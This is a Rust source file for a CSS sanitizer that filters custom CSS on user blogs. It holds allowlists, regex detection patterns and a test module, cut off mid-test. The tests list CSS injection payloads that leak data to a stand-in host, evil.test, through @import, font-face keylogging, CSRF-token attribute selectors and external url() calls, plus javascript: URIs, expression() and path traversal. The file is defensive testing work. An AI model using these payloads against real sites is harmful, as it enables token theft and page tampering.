use laravel::str::Uuid;
use std::collections::{HashMap, HashSet};
use std::sync::LazyLock;

use regex::Regex;
use sha2::{Digest, Sha256};

pub const MAX_CUSTOM_CSS_BYTES: usize = 32_768;
pub const MAX_CUSTOM_CSS_RULES: usize = 300;
pub const MAX_CUSTOM_CSS_Z_INDEX: i32 = 50;
pub const MIN_CUSTOM_CSS_Z_INDEX: i32 = -10;

const ALLOWED_PROPERTIES: [&str; 80] = [
    "color",
    "background",
    "background-color",
    "background-image",
    "background-position",
    "background-repeat",
    "background-size",
    "background-attachment",
    "background-clip",
    "background-origin",
    "border",
    "border-top",
    "border-right",
    "border-bottom",
    "border-left",
    "border-width",
    "border-style",
    "border-color",
    "border-radius",
    "border-top-left-radius",
    "border-top-right-radius",
    "border-bottom-left-radius",
    "border-bottom-right-radius",
    "outline",
    "outline-color",
    "outline-style",
    "outline-width",
    "box-shadow",
    "text-shadow",
    "opacity",
    "backdrop-filter",
    "-webkit-backdrop-filter",
    "filter",
    "transform",
    "transform-origin",
    "transition",
    "transition-property",
    "transition-duration",
    "transition-timing-function",
    "transition-delay",
    "animation",
    "animation-name",
    "animation-duration",
    "animation-timing-function",
    "animation-delay",
    "animation-iteration-count",
    "animation-direction",
    "animation-fill-mode",
    "cursor",
    "font-family",
    "font-size",
    "font-weight",
    "font-style",
    "line-height",
    "letter-spacing",
    "text-align",
    "text-decoration",
    "text-transform",
    "padding",
    "padding-top",
    "padding-right",
    "padding-bottom",
    "padding-left",
    "margin",
    "margin-top",
    "margin-right",
    "margin-bottom",
    "margin-left",
    "gap",
    "list-style",
    "list-style-type",
    "list-style-image",
    "list-style-position",
    "max-width",
    "min-height",
    "z-index",
    "overflow",
    "overflow-x",
    "overflow-y",
    "mix-blend-mode",
];

const ALLOWED_MEDIA_TOKENS: [&str; 15] = [
    "screen",
    "all",
    "and",
    "not",
    "only",
    "min-width",
    "max-width",
    "min-height",
    "max-height",
    "prefers-color-scheme",
    "prefers-reduced-motion",
    "light",
    "dark",
    "reduce",
    "no-preference",
];

static HEX_ESCAPE_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"\\([0-9a-fA-F]{1,6})[ \t\r\n\f]?").expect("valid hex escape regex"));
static PROTECTED_SEL_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)\.(?:platform-shell|platform-protected-island)\b").expect("regex"));
static ALLOWED_ATTR_SEL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)\[\s*(?:data-module-type|data-page-context)\s*=\s*(?:"[a-z0-9_-]+"|'[a-z0-9_-]+'|[a-z0-9_-]+)\s*\]"#)
        .expect("regex")
});
static UNSAFE_SEL_CHARS_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"[<>\\{};]").expect("regex"));
static URL_CALL_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)\burl\s*\(([^)]*)\)").expect("regex"));
static DANGEROUS_VAL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)(expression\s*\(|javascript\s*:|vbscript\s*:|behavior\s*:|-moz-binding|@import|attr\s*\(|image-set\s*\()",
    )
    .expect("regex")
});
static Z_INDEX_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)^(-?\d+)(?:\s*!important)?$").expect("regex"));
static MEDIA_CHARS_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)^[a-z0-9\s(),:\-\.]+$").expect("regex"));
static MEDIA_WORDS_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)[a-z-]+").expect("regex"));
static MEDIA_BAD_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)[;{}\\\\@]|url\s*\(|expression").expect("regex"));
static KEYFRAME_PCT_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^(?:100|\d{1,2}(?:\.\d+)?)%$").expect("regex"));

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SanitizedCss {
    pub css: String,
    pub hash: String,
    pub warnings: Vec<String>,
    pub rule_count: usize,
}

#[derive(Debug, Clone, Default)]
pub struct CssAstSanitizer {
    trusted_hosts: Vec<String>,
}

#[derive(Debug, Clone)]
enum Token {
    LBrace,
    RBrace,
    Semi,
    At(String),
    Quoted(String),
    Raw(String),
}

#[derive(Debug, Clone)]
struct Decl {
    prop: String,
    value: String,
}

#[derive(Debug, Clone)]
enum AstNode {
    AtRule {
        name: String,
        prelude: String,
        block: Option<Vec<AstNode>>,
    },
    Rule {
        prelude: String,
        declarations: Vec<Decl>,
    },
}

impl CssAstSanitizer {
    pub fn new() -> Self {
        Self::default()
    }

    /// Như bản PHP: `url(http(s)://…)` chỉ được trỏ về chính website (host của `APP_URL`).
    pub fn for_app() -> Self {
        let url = laravel::config().app.url.clone();
        let host = url.split_once("://").map_or("", |(_, rest)| rest).split(['/', ':', '?', '#']).next().unwrap_or_default().to_owned();
        Self::with_trusted_hosts([host])
    }

    pub fn with_trusted_hosts(hosts: impl IntoIterator<Item = String>) -> Self {
        Self {
            trusted_hosts: hosts
                .into_iter()
                .map(|h| h.trim().to_ascii_lowercase())
                .filter(|h| !h.is_empty())
                .collect(),
        }
    }

    pub fn sanitize(&self, raw_css: &str, blog_id: Uuid) -> SanitizedCss {
        let mut warnings = Vec::new();
        let cleaned = strip_control_chars(raw_css);
        let mut css_input = cleaned.as_str();

        if css_input.len() > MAX_CUSTOM_CSS_BYTES {
            let mut end = MAX_CUSTOM_CSS_BYTES;
            while end > 0 && !css_input.is_char_boundary(end) {
                end -= 1;
            }
            css_input = &css_input[..end];
            push_warning(
                &mut warnings,
                format!(
                    "Custom CSS vượt quá giới hạn {} KB và đã được cắt bớt.",
                    MAX_CUSTOM_CSS_BYTES / 1024
                ),
            );
        }

        if css_input.trim().is_empty() {
            return SanitizedCss {
                css: String::new(),
                hash: sha256_hex(""),
                warnings: Vec::new(),
                rule_count: 0,
            };
        }

        let tokens = tokenize(css_input);
        let mut cursor = 0usize;
        let ast = parse_stylesheet(&tokens, 0, &mut cursor);

        let mut rule_count = 0usize;
        let mut keyframe_renames: HashMap<String, String> = HashMap::new();
        let mut compiled_blocks: Vec<String> = Vec::new();
        let mut page_decls: Vec<String> = Vec::new();

        for node in &ast {
            if let AstNode::AtRule { name, prelude, .. } = node
                && name.eq_ignore_ascii_case("keyframes")
            {
                let clean_name = decode_css_escapes(prelude).trim().to_owned();
                if !clean_name.is_empty() && is_valid_ident(&clean_name) {
                    keyframe_renames.insert(clean_name.clone(), format!("y360b{blog_id}_{clean_name}"));
                }
            }
        }

        for node in &ast {
            if rule_count >= MAX_CUSTOM_CSS_RULES {
                push_warning(
                    &mut warnings,
                    format!("Đã đạt giới hạn tối đa {MAX_CUSTOM_CSS_RULES} quy tắc CSS."),
                );
                break;
            }

            match node {
                AstNode::AtRule {
                    name,
                    prelude,
                    block,
                } => {
                    let at_lower = name.to_ascii_lowercase();
                    if at_lower == "media" {
                        let Some(children) = block.as_ref() else {
                            continue;
                        };
                        let Some(media_prelude) = sanitize_media_prelude(prelude) else {
                            push_warning(
                                &mut warnings,
                                "Đã chặn @media không hợp lệ hoặc chứa biểu thức cấm.",
                            );
                            continue;
                        };
                        let mut inner_rules = Vec::new();
                        for child in children {
                            if rule_count >= MAX_CUSTOM_CSS_RULES {
                                push_warning(
                                    &mut warnings,
                                    format!(
                                        "Đã đạt giới hạn tối đa {MAX_CUSTOM_CSS_RULES} quy tắc CSS."
                                    ),
                                );
                                break;
                            }
                            match child {
                                AstNode::AtRule { name: child_name, .. } => {
                                    push_warning(
                                        &mut warnings,
                                        format!("Không cho phép lồng at-rule (@{child_name}) trong @media."),
                                    );
                                }
                                AstNode::Rule {
                                    prelude: rule_prelude,
                                    declarations,
                                    ..
                                } => {
                                    if let Some(rendered) = self.compile_qualified_rule(
                                        rule_prelude,
                                        declarations,
                                        blog_id,
                                        &keyframe_renames,
                                        &mut warnings,
                                    ) {
                                        inner_rules.push(format!("    {rendered}"));
                                        rule_count += 1;
                                    }
                                }
                            }
                        }
                        if !inner_rules.is_empty() {
                            compiled_blocks.push(format!(
                                "@media {media_prelude} {{\n{}\n}}",
                                inner_rules.join("\n")
                            ));
                        }
                    } else if at_lower == "keyframes" {
                        let Some(children) = block.as_ref() else {
                            continue;
                        };
                        let orig_name = decode_css_escapes(prelude).trim().to_owned();
                        let Some(renamed) = keyframe_renames.get(&orig_name) else {
                            push_warning(&mut warnings, "Tên @keyframes không hợp lệ.");
                            continue;
                        };
                        let mut frames = Vec::new();
                        for step in children {
                            if let AstNode::Rule {
                                prelude: step_prelude,
                                declarations,
                                ..
                            } = step
                            {
                                let Some(step_sel) = sanitize_keyframe_selector(step_prelude) else {
                                    continue;
                                };
                                let decls = self.sanitize_declarations(
                                    declarations,
                                    &keyframe_renames,
                                    &mut warnings,
                                );
                                if !decls.is_empty() {
                                    frames.push(format!("    {step_sel} {{ {} }}", decls.join(" ")));
                                }
                            }
                        }
                        if !frames.is_empty() {
                            compiled_blocks
                                .push(format!("@keyframes {renamed} {{\n{}\n}}", frames.join("\n")));
                            rule_count += 1;
                        }
                    } else {
                        push_warning(
                            &mut warnings,
                            format!(
                                "Đã chặn @{at_lower} vì lý do bảo mật (chỉ hỗ trợ @media và @keyframes)."
                            ),
                        );
                    }
                }
                AstNode::Rule {
                    prelude,
                    declarations,
                    ..
                } => {
                    if let Some(rendered) = self.compile_qualified_rule(
                        prelude,
                        declarations,
                        blog_id,
                        &keyframe_renames,
                        &mut warnings,
                    ) {
                        compiled_blocks.push(rendered);
                        rule_count += 1;
                        page_decls.extend(self.page_background(
                            prelude,
                            declarations,
                            &keyframe_renames,
                        ));
                    }
                }
            }
        }

        if compiled_blocks.is_empty() {
            return SanitizedCss {
                css: String::new(),
                hash: sha256_hex(""),
                warnings,
                rule_count: 0,
            };
        }

        let body = compiled_blocks.join("\n");
        let mut scoped =
            format!("@scope (.y360-main) to (.platform-protected-island) {{\n{body}\n}}");

        if !page_decls.is_empty() {
            let page_sel = format!(".y360-shell:has(#blog-canvas[data-blog-id=\"{blog_id}\"])");
            let has_fixed_image = page_decls
                .iter()
                .any(|d| d.contains("url(") || d.contains("gradient("));
            if has_fixed_image {
                page_decls.push("background-attachment: fixed;".to_owned());
                scoped = format!(
                    "#blog-canvas[data-blog-id=\"{blog_id}\"] {{ background-attachment: fixed; }}\n{scoped}"
                );
            }
            scoped = format!("{page_sel} {{ {} }}\n{scoped}", page_decls.join(" "));
        }

        let hash = sha256_hex(&scoped);
        SanitizedCss {
            css: scoped,
            hash,
            warnings,
            rule_count,
        }
    }

    fn page_background(
        &self,
        prelude: &str,
        declarations: &[Decl],
        keyframe_renames: &HashMap<String, String>,
    ) -> Vec<String> {
        let decoded = decode_css_escapes(prelude);
        let selectors = split_top_level_commas(decoded.trim());
        let targets_root = selectors.into_iter().any(|s| {
            matches!(
                s.trim().to_ascii_lowercase().as_str(),
                "body" | "html" | ":root"
            )
        });
        if !targets_root {
            return Vec::new();
        }

        let background_decls: Vec<Decl> = declarations
            .iter()
            .filter(|d| {
                matches!(
                    d.prop.trim().to_ascii_lowercase().as_str(),
                    "background"
                        | "background-color"
                        | "background-image"
                        | "background-repeat"
                        | "background-size"
                        | "background-position"
                )
            })
            .cloned()
            .collect();

        let mut ignored = Vec::new();
        self.sanitize_declarations(&background_decls, keyframe_renames, &mut ignored)
    }

    fn compile_qualified_rule(
        &self,
        prelude: &str,
        declarations: &[Decl],
        blog_id: Uuid,
        keyframe_renames: &HashMap<String, String>,
        warnings: &mut Vec<String>,
    ) -> Option<String> {
        let selectors = sanitize_and_prefix_selectors(prelude, blog_id, warnings);
        if selectors.is_empty() {
            return None;
        }
        let decls = self.sanitize_declarations(declarations, keyframe_renames, warnings);
        if decls.is_empty() {
            return None;
        }
        Some(format!("{} {{ {} }}", selectors.join(", "), decls.join(" ")))
    }

    fn sanitize_declarations(
        &self,
        declarations: &[Decl],
        keyframe_renames: &HashMap<String, String>,
        warnings: &mut Vec<String>,
    ) -> Vec<String> {
        let allowed_set: HashSet<&'static str> = ALLOWED_PROPERTIES.into_iter().collect();
        let mut result = Vec::new();

        for decl in declarations {
            let prop = decl.prop.trim().to_ascii_lowercase();
            let val = decl.value.trim();

            if !allowed_set.contains(prop.as_str()) {
                push_warning(
                    warnings,
                    format!("Đã bỏ thuộc tính không nằm trong danh sách trắng: {prop}."),
                );
                continue;
            }

            if DANGEROUS_VAL_RE.is_match(val) {
                push_warning(
                    warnings,
                    format!("Đã chặn giá trị nguy hiểm trong thuộc tính {prop}."),
                );
                continue;
            }

            if prop == "z-index" {
                let Some(caps) = Z_INDEX_RE.captures(val) else {
                    push_warning(warnings, "Giá trị z-index phải là số nguyên.");
                    continue;
                };
                let Ok(num) = caps[1].parse::<i32>() else {
                    push_warning(warnings, "Giá trị z-index phải là số nguyên.");
                    continue;
                };
                if !(MIN_CUSTOM_CSS_Z_INDEX..=MAX_CUSTOM_CSS_Z_INDEX).contains(&num) {
                    push_warning(
                        warnings,
                        format!(
                            "Đã chặn z-index={num} vượt trần an toàn ({MIN_CUSTOM_CSS_Z_INDEX}..{MAX_CUSTOM_CSS_Z_INDEX})."
                        ),
                    );
                    continue;
                }
            }

            let Some(mut sanitized_val) = self.sanitize_urls_in_value(val, &prop, warnings) else {
                continue;
            };

            if prop == "animation-name" {
                if let Some(renamed) = keyframe_renames.get(&sanitized_val) {
                    sanitized_val = renamed.clone();
                }
            } else if prop == "animation" {
                for (orig, renamed) in keyframe_renames {
                    sanitized_val = replace_ident_token(&sanitized_val, orig, renamed);
                }
            }

            result.push(format!("{prop}: {sanitized_val};"));
        }

        result
    }

    fn sanitize_urls_in_value(
        &self,
        value: &str,
        prop: &str,
        warnings: &mut Vec<String>,
    ) -> Option<String> {
        if !URL_CALL_RE.is_match(value) {
            return Some(value.to_owned());
        }

        let mut invalid = false;
        let rewritten = URL_CALL_RE.replace_all(value, |caps: &regex::Captures<'_>| {
            let mut inner = caps[1].trim();
            if (inner.starts_with('"') && inner.ends_with('"') && inner.len() >= 2)
                || (inner.starts_with('\'') && inner.ends_with('\'') && inner.len() >= 2)
            {
                inner = &inner[1..inner.len() - 1];
            }
            let decoded = decode_css_escapes(inner).trim().to_owned();
            if !self.is_trusted_media_url(&decoded) {
                invalid = true;
                return String::new();
            }
            format!("url(\"{}\")", decoded.replace('"', ""))
        });

        if invalid {
            push_warning(
                warnings,
                format!("Đã chặn url(...) trỏ ra ngoài miền nội bộ trong thuộc tính {prop}."),
            );
            None
        } else {
            Some(rewritten.into_owned())
        }
    }

    fn is_trusted_media_url(&self, url: &str) -> bool {
        if url.is_empty()
            || url.bytes().any(|b| b <= 0x20)
            || url.contains("..")
            || url.starts_with("//")
        {
            return false;
        }

        if url.starts_with("/storage/")
            || url.starts_with("/static/saola/")
            || url.starts_with("/api/media/assets/")
        {
            return true;
        }

        let lower = url.to_ascii_lowercase();
        let rest = if let Some(after) = lower.strip_prefix("https://") {
            after
        } else if let Some(after) = lower.strip_prefix("http://") {
            after
        } else {
            return false;
        };

        let authority = rest.split(['/', '?', '#']).next().unwrap_or("");
        let host = authority.split(':').next().unwrap_or("");
        !host.is_empty() && self.trusted_hosts.iter().any(|allowed| allowed == host)
    }
}

fn push_warning(warnings: &mut Vec<String>, msg: impl Into<String>) {
    let msg = msg.into();
    if !warnings.contains(&msg) {
        warnings.push(msg);
    }
}

fn sha256_hex(input: &str) -> String {
    hex::encode(Sha256::digest(input.as_bytes()))
}

fn strip_control_chars(raw: &str) -> String {
    raw.chars()
        .filter(|&ch| {
            let c = ch as u32;
            c != 0 && !(0x01..=0x08).contains(&c) && c != 0x0B && c != 0x0C && !(0x0E..=0x1F).contains(&c) && c != 0x7F
        })
        .collect()
}

fn is_valid_ident(s: &str) -> bool {
    let mut chars = s.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    (first.is_ascii_alphabetic() || first == '_' || first == '-')
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
}

fn replace_ident_token(haystack: &str, needle: &str, replacement: &str) -> String {
    let Ok(re) = Regex::new(&format!(r"\b{}\b", regex::escape(needle))) else {
        return haystack.to_owned();
    };
    re.replace_all(haystack, replacement).into_owned()
}

fn tokenize(css: &str) -> Vec<Token> {
    let bytes = css.as_bytes();
    let len = bytes.len();
    let mut tokens = Vec::new();
    let mut i = 0usize;

    while i < len {
        let ch = bytes[i];

        if ch == b'/' && i + 1 < len && bytes[i + 1] == b'*' {
            if let Some(pos) = css[i + 2..].find("*/") {
                i = i + 2 + pos + 2;
            } else {
                i = len;
            }
            continue;
        }

        if ch == b'"' || ch == b'\'' {
            let quote = ch;
            let start = i;
            i += 1;
            while i < len {
                let c = bytes[i];
                if c == b'\\' && i + 1 < len {
                    i += 2;
                    continue;
                }
                if c == quote {
                    i += 1;
                    break;
                }
                i += next_char_len(css, i);
            }
            tokens.push(Token::Quoted(css[start..i].to_owned()));
            continue;
        }

        if ch == b'{' {
            tokens.push(Token::LBrace);
            i += 1;
            continue;
        }
        if ch == b'}' {
            tokens.push(Token::RBrace);
            i += 1;
            continue;
        }
        if ch == b';' {
            tokens.push(Token::Semi);
            i += 1;
            continue;
        }

        if ch == b'@' && i + 1 < len && (is_ident_start_byte(bytes[i + 1]) || bytes[i + 1] == b'\\')
        {
            let name_start = i + 1;
            i += 1;
            while i < len && (is_ident_char_byte(bytes[i]) || bytes[i] == b'\\') {
                if bytes[i] == b'\\' && i + 1 < len {
                    i += 1 + next_char_len(css, i + 1);
                } else {
                    i += 1;
                }
            }
            let name = decode_css_escapes(&css[name_start..i]);
            tokens.push(Token::At(name));
            continue;
        }

        let start = i;
        while i < len {
            let c = bytes[i];
            if c == b'{' || c == b'}' || c == b';' || c == b'"' || c == b'\'' {
                break;
            }
            if c == b'/' && i + 1 < len && bytes[i + 1] == b'*' {
                break;
            }
            if c == b'@' && i > start {
                break;
            }
            if c == b'\\' && i + 1 < len {
                i += 1 + next_char_len(css, i + 1);
                continue;
            }
            i += next_char_len(css, i);
        }

        if i == start && i < len {
            i += next_char_len(css, i);
        }

        if i > start {
            tokens.push(Token::Raw(css[start..i].to_owned()));
        }
    }

    tokens
}

fn next_char_len(s: &str, idx: usize) -> usize {
    s[idx..].chars().next().map_or(1, char::len_utf8)
}

fn is_ident_start_byte(b: u8) -> bool {
    b.is_ascii_alphabetic() || b == b'_' || b == b'-'
}

fn is_ident_char_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_' || b == b'-'
}

fn token_str(tok: &Token) -> &str {
    match tok {
        Token::LBrace => "{",
        Token::RBrace => "}",
        Token::Semi => ";",
        Token::At(s) | Token::Quoted(s) | Token::Raw(s) => s.as_str(),
    }
}

fn parse_stylesheet(tokens: &[Token], depth: usize, cursor: &mut usize) -> Vec<AstNode> {
    if depth > 3 {
        return Vec::new();
    }

    let mut nodes = Vec::new();
    let count = tokens.len();
    let mut prelude = String::new();

    while *cursor < count {
        match &tokens[*cursor] {
            Token::RBrace => {
                *cursor += 1;
                break;
            }
            Token::At(at_name) => {
                prelude.clear();
                let at_name = at_name.clone();
                *cursor += 1;
                let mut at_prelude = String::new();
                while *cursor < count
                    && !matches!(tokens[*cursor], Token::LBrace | Token::Semi | Token::RBrace)
                {
                    at_prelude.push_str(token_str(&tokens[*cursor]));
                    *cursor += 1;
                }

                if *cursor < count && matches!(tokens[*cursor], Token::Semi) {
                    *cursor += 1;
                    nodes.push(AstNode::AtRule {
                        name: at_name,
                        prelude: at_prelude.trim().to_owned(),
                        block: None,
                    });
                    continue;
                }

                if *cursor < count && matches!(tokens[*cursor], Token::LBrace) {
                    *cursor += 1;
                    let children = parse_stylesheet(tokens, depth + 1, cursor);
                    nodes.push(AstNode::AtRule {
                        name: at_name,
                        prelude: at_prelude.trim().to_owned(),
                        block: Some(children),
                    });
                    continue;
                }
                continue;
            }
            Token::Semi => {
                prelude.clear();
                *cursor += 1;
                continue;
            }
            Token::LBrace => {
                *cursor += 1;
                let selector = prelude.trim().to_owned();
                prelude.clear();
                let (_block_nodes, declarations) = parse_block_body(tokens, depth + 1, cursor);
                nodes.push(AstNode::Rule {
                    prelude: selector,
                    declarations,
                });
                continue;
            }
            other => {
                prelude.push_str(token_str(other));
                *cursor += 1;
            }
        }
    }

    nodes
}

fn parse_block_body(
    tokens: &[Token],
    depth: usize,
    cursor: &mut usize,
) -> (Vec<AstNode>, Vec<Decl>) {
    let count = tokens.len();
    let mut scan = *cursor;
    let mut brace_depth = 1usize;
    let mut has_nested_rules = false;

    while scan < count && brace_depth > 0 {
        match tokens[scan] {
            Token::LBrace => {
                has_nested_rules = true;
                break;
            }
            Token::RBrace => {
                brace_depth -= 1;
            }
            _ => {}
        }
        scan += 1;
    }

    if has_nested_rules {
        return (parse_stylesheet(tokens, depth, cursor), Vec::new());
    }

    let mut declarations = Vec::new();
    let mut buffer = String::new();
    while *cursor < count {
        match &tokens[*cursor] {
            Token::RBrace => {
                *cursor += 1;
                push_decl_buffer(&buffer, &mut declarations);
                break;
            }
            Token::Semi => {
                *cursor += 1;
                push_decl_buffer(&buffer, &mut declarations);
                buffer.clear();
            }
            other => {
                buffer.push_str(token_str(other));
                *cursor += 1;
            }
        }
    }

    (Vec::new(), declarations)
}

fn push_decl_buffer(buffer: &str, declarations: &mut Vec<Decl>) {
    let trimmed = buffer.trim();
    if trimmed.is_empty() {
        return;
    }
    let Some((raw_prop, raw_val)) = trimmed.split_once(':') else {
        return;
    };
    let prop = raw_prop.trim();
    let val = raw_val.trim();
    if !prop.is_empty() && !val.is_empty() {
        declarations.push(Decl {
            prop: decode_css_escapes(prop).to_ascii_lowercase(),
            value: decode_css_escapes(val),
        });
    }
}

fn sanitize_and_prefix_selectors(
    raw_selector_list: &str,
    blog_id: Uuid,
    warnings: &mut Vec<String>,
) -> Vec<String> {
    let decoded = decode_css_escapes(raw_selector_list);
    let trimmed = decoded.trim();
    if trimmed.is_empty() {
        return Vec::new();
    }

    let parts = split_top_level_commas(trimmed);
    let prefix = format!("#blog-canvas[data-blog-id=\"{blog_id}\"]");
    let mut safe = Vec::new();

    for part in parts {
        let collapsed: String = part.split_whitespace().collect::<Vec<_>>().join(" ");
        if collapsed.is_empty() {
            continue;
        }

        if PROTECTED_SEL_RE.is_match(&collapsed) {
            push_warning(
                warnings,
                "Đã chặn bộ chọn tác động vào khung bảo vệ nền tảng (.platform-shell / .platform-protected-island).",
            );
            continue;
        }

        if collapsed.contains('[') {
            let without_allowed = ALLOWED_ATTR_SEL_RE.replace_all(&collapsed, "");
            if without_allowed.contains('[') {
                push_warning(
                    warnings,
                    "Đã chặn bộ chọn thuộc tính [...] để chống rò rỉ dữ liệu qua CSS.",
                );
                continue;
            }
        }

        if UNSAFE_SEL_CHARS_RE.is_match(&collapsed) || URL_CALL_RE.is_match(&collapsed) {
            push_warning(
                warnings,
                "Đã loại bỏ bộ chọn chứa ký tự không an toàn.",
            );
            continue;
        }

        safe.push(remap_legacy_root_selector(&collapsed, &prefix));
    }

    safe
}

fn remap_legacy_root_selector(sel: &str, prefix: &str) -> String {
    let lower = sel.to_ascii_lowercase();

    for (legacy, ctx) in [
        ("body.blog_my", "home"),
        ("body.guestbook", "guestbook"),
        ("body.profile_view", "profile"),
    ] {
        if let Some(rest) = strip_selector_keyword(&lower, sel, legacy) {
            return format!("{prefix}[data-page-context=\"{ctx}\"]{rest}");
        }
    }

    for root_kw in ["html", "body", ":root"] {
        if let Some(rest) = strip_selector_keyword(&lower, sel, root_kw) {
            return if rest.trim().is_empty() {
                prefix.to_owned()
            } else {
                format!("{prefix}{rest}")
            };
        }
    }

    if let Some(rest) = strip_selector_keyword(&lower, sel, "#blog-canvas") {
        return format!("{prefix}{rest}");
    }

    format!("{prefix} {sel}")
}

fn strip_selector_keyword<'a>(lower: &str, original: &'a str, kw: &str) -> Option<&'a str> {
    if !lower.starts_with(kw) {
        return None;
    }
    let rest = &original[kw.len()..];
    match rest.chars().next() {
        None => Some(rest),
        Some(ch) if ch.is_whitespace() || matches!(ch, ':' | '.' | '#' | '[' | '>' | '+' | '~') => {
            Some(rest)
        }
        _ => None,
    }
}

fn sanitize_media_prelude(prelude: &str) -> Option<String> {
    let decoded = decode_css_escapes(prelude).trim().to_ascii_lowercase();
    if decoded.is_empty() || MEDIA_BAD_RE.is_match(&decoded) || !MEDIA_CHARS_RE.is_match(&decoded) {
        return None;
    }

    let allowed: HashSet<&'static str> = ALLOWED_MEDIA_TOKENS
        .into_iter()
        .chain(["px", "em", "rem"])
        .collect();

    for mat in MEDIA_WORDS_RE.find_iter(&decoded) {
        let word = mat.as_str().to_ascii_lowercase();
        if !allowed.contains(word.as_str()) {
            return None;
        }
    }

    Some(decoded)
}

fn sanitize_keyframe_selector(prelude: &str) -> Option<String> {
    let decoded = decode_css_escapes(prelude).trim().to_ascii_lowercase();
    let mut clean = Vec::new();
    for part in split_top_level_commas(&decoded) {
        let p = part.trim();
        if p == "from" || p == "to" || KEYFRAME_PCT_RE.is_match(p) {
            clean.push(p.to_owned());
        } else {
            return None;
        }
    }
    if clean.is_empty() {
        None
    } else {
        Some(clean.join(", "))
    }
}

pub fn decode_css_escapes(input: &str) -> String {
    let after_hex = HEX_ESCAPE_RE.replace_all(input, |caps: &regex::Captures<'_>| {
        let Ok(code) = u32::from_str_radix(&caps[1], 16) else {
            return "\u{FFFD}".to_owned();
        };
        if code == 0 || code > 0x10_FFFF || (0xD800..=0xDFFF).contains(&code) {
            return "\u{FFFD}".to_owned();
        }
        char::from_u32(code).map_or_else(|| "\u{FFFD}".to_owned(), |c| c.to_string())
    });

    let mut out = String::with_capacity(after_hex.len());
    let mut chars = after_hex.chars().peekable();
    while let Some(ch) = chars.next() {
        if ch == '\\'
            && let Some(&next) = chars.peek()
            && !matches!(next, '\r' | '\n' | '\u{000C}')
            && !next.is_ascii_hexdigit()
        {
            out.push(chars.next().expect("peeked char"));
            continue;
        }
        out.push(ch);
    }
    out
}

fn split_top_level_commas(input: &str) -> Vec<&str> {
    let mut parts = Vec::new();
    let bytes = input.as_bytes();
    let mut start = 0usize;
    let mut i = 0usize;
    let mut paren = 0usize;
    let mut bracket = 0usize;
    let mut quote: Option<u8> = None;

    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = quote {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if b == q {
                quote = None;
            }
            i += 1;
            continue;
        }
        match b {
            b'"' | b'\'' => quote = Some(b),
            b'(' => paren += 1,
            b')' if paren > 0 => paren -= 1,
            b'[' => bracket += 1,
            b']' if bracket > 0 => bracket -= 1,
            b',' if paren == 0 && bracket == 0 => {
                parts.push(&input[start..i]);
                start = i + 1;
            }
            _ => {}
        }
        i += 1;
    }

    parts.push(&input[start..]);
    parts
}

#[cfg(test)]
mod tests {
    use super::{CssAstSanitizer, MAX_CUSTOM_CSS_RULES};

    #[test]
    fn blocks_owasp_css_injection_exfiltration_and_ui_redressing_payloads() {
        let sanitizer = CssAstSanitizer::new();

        let payloads = [
            ("import basic", r#"@import "https://evil.test/steal.css";"#),
            ("import url", r#"@import url(https://evil.test/steal.css);"#),
            ("import escaped", r#"@\69\6d\70\6f\72\74 "https://evil.test/a.css";"#),
            ("import comment", r#"@imp/**/ort "https://evil.test/b.css";"#),
            ("import nested media", r#"@media screen { @import "https://evil.test/c.css"; }"#),
            ("font-face keylogger", r#"@font-face { font-family: spy; src: url(https://evil.test/a); unicode-range: U+0041; }"#),
            ("charset rule", r#"@charset "UTF-7";"#),
            ("namespace rule", r#"@namespace svg "http://www.w3.org/2000/svg";"#),
            ("csrf attr prefix", r#"input[name=csrf_token][value^="a"] { background: url(/storage/ok.png); }"#),
            ("attr starts with", r#"input[value^="abc"] { color: red; }"#),
            ("attr contains", r#"a[href*="token"] { color: red; }"#),
            ("attr ends", r#"input[name$="secret"] { color: red; }"#),
            ("attr tilde", r#"[class~="csrf"] { color: red; }"#),
            ("attr pipe", r#"[lang|="vi"] { color: red; }"#),
            ("any value attr", r#"input[value="x"] { color: red; }"#),
            ("platform shell", r#".platform-shell { display: none !important; }"#),
            ("protected island", r#".platform-protected-island { opacity: 0; visibility: hidden; }"#),
            ("nested protected", r#"#blog-canvas .platform-protected-island { display: none; }"#),
            ("external url", r#".ycntmod { background-image: url(https://evil.test/leak.png); }"#),
            ("escaped url", r#".ycntmod { background: \75\72\6c(https://evil.test/escaped.png); }"#),
            ("comment split url", r#".ycntmod { background: u/**/rl(https://evil.test/comment.png); }"#),
            ("data uri url", r#".ycntmod { background: url(data:image/svg+xml;base64,PHN2Zz4=); }"#),
            ("javascript uri", r#".ycntmod { background: url(javascript:alert(1)); }"#),
            ("vbscript uri", r#".ycntmod { background: url(vbscript:msgbox(1)); }"#),
            ("ie expression", r#".ycntmod { color: expression(alert(1)); }"#),
            ("escaped expression", r#".ycntmod { color: ex/**/pression(alert(1)); }"#),
            ("behavior htc", r#".ycntmod { behavior: url(/storage/xss.htc); }"#),
            ("moz binding", r#".ycntmod { -moz-binding: url(/storage/xbl.xml); }"#),
            ("z-index overlay", r#".ycntmod { z-index: 9999; }"#),
            ("position fixed", r#".ycntmod { position: fixed; top: 0; }"#),
            ("path traversal", r#".ycntmod { background: url(/storage/../../etc/passwd); }"#),
            ("protocol relative", r#".ycntmod { background: url(//evil.test/leak.png); }"#),
            ("attr exfiltration", r#".ycntmod { content: attr(data-secret); }"#),
        ];

        for (label, payload) in payloads {
            let res = sanitizer.sanitize(payload, laravel::str::Uuid::from_u128(42));
            assert!(!res.css.contains("evil.test"), "{label} leaked evil.test");
